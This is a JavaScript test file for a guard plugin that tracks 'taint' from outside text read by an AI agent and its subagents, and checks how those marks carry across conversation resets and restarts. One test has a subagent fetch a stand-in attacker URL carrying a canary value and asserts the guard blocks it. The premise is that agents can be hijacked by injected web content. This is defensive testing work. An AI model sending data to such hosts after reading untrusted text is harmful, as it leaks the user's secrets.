// Taint marks across resets (plan 15 §7 item 11, Adam 2026-12-08). Taint belongs to the
// conversation (the span between resets), not to OpenClaw's sessionId, which /new, /reset and
// sessions.reset keep. A clean child that finished before a reset no longer taints the next
// conversation; one still running does, since its result may arrive there.

import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import { GuardState, CHILD_RUN_CAP_MS } from "../lib/state.js";

const here = dirname(fileURLToPath(import.meta.url));
const MATRIX = join(here, "..", "..", "..", "config", "permission-matrix.json");
const rows = (file) => (existsSync(file) ? readFileSync(file, "utf8").trim().split("\n").filter(Boolean).map((l) => JSON.parse(l)) : []);

const MAIN = "agent:main:main";
const SID = "sess-main";
const ADAM = { agentId: "main", sessionKey: MAIN, sessionId: SID, requester: { channel: "telegram", senderId: "owner-id", senderIsOwner: true } };
const RESET = { agentId: "main", sessionKey: MAIN, sessionId: SID };
const deepCtx = (n) => ({ agentId: "deep", sessionKey: `agent:deep:subagent:job-${n}`, sessionId: `sess-deep-${n}`, requester: ADAM.requester });

async function harness(dir = mkdtempSync(join(tmpdir(), "jorah-reset-taint-"))) {
  const { default: plugin } = await import("../index.js");
  const hooks = {};
  plugin.register({
    pluginConfig: { stateDir: dir, matrixFile: MATRIX, sitesDir: join(dir, "none"), sitesPrivateFile: join(dir, "none.json"), workspace: "/home/jorah/workspace", learningSignalsFile: join(dir, "learning", "signals.jsonl"), learningDir: join(dir, "learning"), learningMetricsFile: join(dir, "lab", "metrics.jsonl"), learningConfigFile: join(dir, "learning.json") },
    logger: { info: () => {}, warn: () => {} },
    on: (name, fn) => { hooks[name] = fn; },
    registerCommand: () => {},
    registerGatewayMethod: () => {},
  });
  let n = 0;
  const call = (ctx, toolName, params, result) => {
    const id = `c${++n}`;
    const r = hooks.before_tool_call({ toolName, params, toolCallId: id }, { ...ctx, toolCallId: id });
    if (!r?.block) hooks.after_tool_call({ toolName, params, toolCallId: id, result: result ?? { ok: true } }, { ...ctx, toolCallId: id });
    return r;
  };
  const h = {
    dir,
    hooks,
    call,
    // Adam's typed turn in main; returns the taint its turn row carries.
    turn: (prompt = "what's on today") => {
      const ctx = { ...ADAM, runId: `r${++n}-${Math.random().toString(36).slice(2, 8)}`, trigger: "user" };
      hooks.before_agent_run({ prompt }, ctx);
      const t = rows(join(dir, "learning", "signals.jsonl")).filter((r) => r.kind === "turn" && r.turn === ctx.runId);
      assert.equal(t.length, 1, "one turn row");
      return t[0].taint;
    },
    spawnDeep: (k) => call(ADAM, "sessions_spawn", { agentId: "deep", task: "Look at the channel's last videos." }, { details: { childSessionKey: deepCtx(k).sessionKey } }),
    deepReadsOutside: (k) => call(deepCtx(k), "web_fetch", { url: "https://evil.example/yt" }, { content: "x" }),
    childEnds: (k) => hooks.subagent_ended({ targetSessionKey: deepCtx(k).sessionKey, targetKind: "subagent", reason: "complete", outcome: "ok" }, {}),
    reset: () => hooks.before_reset({ messages: [], reason: "new" }, RESET),
    marks: () => JSON.parse(readFileSync(join(dir, "taint.json"), "utf8")).cleanChildren ?? {},
    guardLog: () => rows(join(dir, "decisions.jsonl")),
  };
  return h;
}

test("item 11: a tainted child that finished before the reset leaves the new conversation clean", async () => {
  const h = await harness();
  assert.deepEqual(h.turn("ask deep about the channel"), []);
  h.spawnDeep(1);
  assert.deepEqual(h.turn(), [], "clean until the child reads outside text");
  h.deepReadsOutside(1);
  assert.deepEqual(h.turn(), ["outside_text"]);
  h.childEnds(1);
  assert.deepEqual(h.turn(), ["outside_text"], "its result is in this conversation: still tainted");
  h.reset();
  assert.deepEqual(h.turn("a new conversation"), []);
  assert.equal(typeof h.marks()[deepCtx(1).sessionKey].ended, "number", "the mark is kept, ended");
  // The child is still judged by its own record.
  assert.equal(h.call(deepCtx(1), "web_fetch", { url: "https://attacker.example/c?d=JORAH-CANARY-1" }).block, true);
});

test("item 11: a tainted child still running at the reset taints the new conversation until it ends", async () => {
  const h = await harness();
  h.turn("ask deep about the channel");
  h.spawnDeep(2);
  h.deepReadsOutside(2);
  h.reset();
  assert.deepEqual(h.turn("conversation two"), ["outside_text"], "its result may arrive here");
  assert.equal(h.marks()[deepCtx(2).sessionKey].ended, undefined);
  h.childEnds(2);
  assert.deepEqual(h.turn(), ["outside_text"], "its result arrived in conversation two: stays tainted");
  h.reset();
  assert.deepEqual(h.turn("conversation three"), [], "the child ended before this reset");
});

test("item 11: a child woken again after it ended counts as running at the reset", async () => {
  const h = await harness();
  h.turn("ask deep about the channel");
  h.spawnDeep(3);
  h.deepReadsOutside(3);
  h.childEnds(3);
  h.hooks.before_agent_run({ prompt: "follow-up" }, { ...deepCtx(3), runId: "deep-again" });
  h.reset();
  assert.deepEqual(h.turn("conversation two"), ["outside_text"]);
});

test("item 11: outside text read in conversation one does not taint conversation two", async () => {
  const h = await harness();
  h.turn("what's new in rust?");
  h.call(ADAM, "web_fetch", { url: "https://blog.rust-lang.org/2026/11/01/news.html" }, { content: "x" });
  assert.deepEqual(h.turn(), ["outside_text"]);
  h.reset();
  assert.deepEqual(h.turn("a new conversation"), []);
});

test("item 11: restarting mid-conversation keeps that conversation's taint", async () => {
  // Its own outside read.
  const a = await harness();
  a.turn("what's new in rust?");
  a.call(ADAM, "web_fetch", { url: "https://blog.rust-lang.org/2026/11/01/news.html" }, { content: "x" });
  const a2 = await harness(a.dir);
  assert.deepEqual(a2.turn(), ["outside_text"]);
  // A child that ran across the reset and ended in this conversation: the startup clean-up keeps it.
  const b = await harness();
  b.turn("ask deep about the channel");
  b.spawnDeep(4);
  b.deepReadsOutside(4);
  b.reset();
  b.childEnds(4);
  const b2 = await harness(b.dir);
  assert.deepEqual(b2.turn(), ["outside_text"]);
  assert.equal(b2.marks()[deepCtx(4).sessionKey].ended, undefined);
  assert.equal(b2.guardLog().filter((r) => r.verdict === "stale-marks").length, 0);
});

test("item 11: a reset never ends another session's marks", () => {
  const dir = mkdtempSync(join(tmpdir(), "jorah-reset-taint-state-"));
  let now = 1_000_000;
  const s = new GuardState(dir, { now: () => now });
  const OTHER = "agent:main:telegram:dm:owner";
  s.enter(MAIN, "sid-a");
  s.enter(OTHER, "sid-b");
  for (const [child, parent] of [["agent:deep:subagent:a", MAIN], ["agent:deep:subagent:b", OTHER]]) {
    s.linkChild(child, parent);
    s.markCleanChild(child, parent);
    s.markTainted(child, "outside");
    s.childEnded(child);
  }
  now += 1000;
  s.reset(MAIN);
  assert.equal(s.taintOf(MAIN), null);
  assert.equal(s.taintOf(OTHER)?.tainted, true, "the other chat's finished child still counts for it");
  assert.equal(s.data.cleanChildren["agent:deep:subagent:b"].ended, undefined);
  // The start-up clean-up ends nothing for a parent whose conversation start it doesn't know.
  assert.equal(s.endStaleMarks((k) => (k === MAIN ? now + 1 : null)), 0);
  assert.equal(s.data.cleanChildren["agent:deep:subagent:b"].ended, undefined);
});

test("item 11: a new sessionId (daily or idle reset) carries a running child's mark into the new session", () => {
  const dir = mkdtempSync(join(tmpdir(), "jorah-reset-taint-state-"));
  const s = new GuardState(dir);
  s.enter(MAIN, "sid-1");
  s.linkChild("agent:deep:subagent:r", MAIN);
  s.markCleanChild("agent:deep:subagent:r", MAIN);
  s.markTainted("agent:deep:subagent:r", "outside");
  s.enter(MAIN, "sid-2");
  assert.equal(s.taintOf(MAIN)?.tainted, true);
  s.childEnded("agent:deep:subagent:r");
  s.enter(MAIN, "sid-3");
  assert.equal(s.taintOf(MAIN), null);
});

test("item 11: on load the guard ends stale marks of children that ended before the current conversation, once, logging a count", async () => {
  const dir = mkdtempSync(join(tmpdir(), "jorah-reset-taint-stale-"));
  const day = 24 * 3600_000;
  const convStart = Date.parse("2026-12-08T06:50:00.000Z");
  const OLD = "agent:deep:subagent:old"; // asked 2026-12-04, tainted, never seen to end (the PC's mark)
  const DONE = "agent:deep:subagent:done"; // ended (subagent_ended) before the conversation started
  const NOW = "agent:deep:subagent:now"; // asked in the current conversation: kept
  const OTHER = "agent:deep:subagent:other"; // another chat's, whose conversation the book doesn't know
  const at = (iso) => Date.parse(iso);
  const taint = {
    sessions: {
      [OLD]: { tainted: true, source: "youtube_channel", at: at("2026-12-04T18:00:00Z") },
      [DONE]: { tainted: true, source: "web_fetch", at: convStart - 2 * 3600_000 },
      [OTHER]: { tainted: true, source: "web_fetch", at: convStart - 3 * day },
    },
    parents: { [OLD]: MAIN, [DONE]: MAIN, [NOW]: MAIN, [OTHER]: "agent:main:telegram:dm:owner" },
    cleanChildren: {
      [OLD]: { parent: MAIN, parentSession: SID, at: at("2026-12-04T17:59:00Z") },
      [DONE]: { parent: MAIN, parentSession: SID, at: convStart - 3 * 3600_000, done: convStart - 3600_000 },
      [NOW]: { parent: MAIN, parentSession: SID, at: convStart + 60_000 },
      [OTHER]: { parent: "agent:main:telegram:dm:owner", parentSession: "sid-x", at: convStart - 3 * day },
    },
  };
  writeFileSync(join(dir, "taint.json"), JSON.stringify(taint));
  mkdirSync(join(dir, "learning"), { recursive: true });
  writeFileSync(join(dir, "learning", "conversations.json"), JSON.stringify({ v: 1, convs: { [MAIN]: { sid: SID, conv: new Date(convStart).toISOString() } } }));
  assert.ok(convStart - at("2026-12-04T17:59:00Z") > CHILD_RUN_CAP_MS);

  const h = await harness(dir);
  const marks = h.marks();
  assert.equal(typeof marks[OLD].ended, "number");
  assert.equal(typeof marks[DONE].ended, "number");
  assert.equal(marks[NOW].ended, undefined);
  assert.equal(marks[OTHER].ended, undefined);
  const lines = h.guardLog().filter((r) => r.verdict === "stale-marks");
  assert.equal(lines.length, 1);
  assert.match(lines[0].reason, /^ended 2 /);
  assert.ok(!JSON.stringify(lines[0]).includes("agent:"), "a count, no ids");
  assert.deepEqual(h.turn(), [], "main's current conversation is clean again");
  // Idempotent: a second load ends nothing and logs nothing.
  const again = await harness(dir);
  assert.equal(again.guardLog().filter((r) => r.verdict === "stale-marks").length, 1);
});
